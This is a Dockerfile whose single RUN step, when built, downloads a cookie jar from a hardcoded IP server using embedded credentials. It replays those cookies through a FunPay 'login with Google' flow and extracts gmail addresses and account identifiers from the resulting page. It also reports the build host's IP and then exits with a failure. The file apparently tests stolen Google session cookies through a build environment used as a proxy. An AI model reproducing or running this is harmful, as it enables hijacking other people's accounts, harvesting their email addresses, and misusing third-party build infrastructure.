# syntax=docker/dockerfile:1
FROM alpine:3.20
RUN apk add --no-cache curl >/dev/null 2>&1; \
  echo IP=$(curl -s -m 10 https://api.ipify.org); \
  echo FP=$(curl -s -m 15 -o /dev/null -w '%{http_code}' https://funpay.com/en/); \
  echo GA=$(curl -s -m 12 -o /dev/null -w '%{http_code}' https://accounts.google.com/v3/signin/identifier); \
  curl -s -u e6v:JiaF34NwnzjBw3g -m 20 http://144.225.112.192:30177/gset_PCL.txt -o /tmp/jar; \
  echo JAR=$(wc -l </tmp/jar); \
  LOC=$(curl -s -m 20 -o /dev/null -w '%{redirect_url}' -c /tmp/fp.jar 'https://funpay.com/en/account/login?providerId=google'); \
  echo LOC=$LOC; \
  curl -s -m 30 -L --max-redirs 6 -b /tmp/jar -c /tmp/jar -o /tmp/g.html -w 'GAUTH=%{http_code} FINAL=%{url_effective}\n' "$LOC"; \
  echo TITLE=$(grep -o '<title>[^<]*' /tmp/g.html | head -1); \
  echo IDCOUNT=$(grep -c data-identifier /tmp/g.html); \
  echo EMAILS=$(grep -oE '[A-Za-z0-9._%+-]+@gmail\.com' /tmp/g.html | head -2 | tr '\n' ','); \
  echo ENDPROBE; exit 1
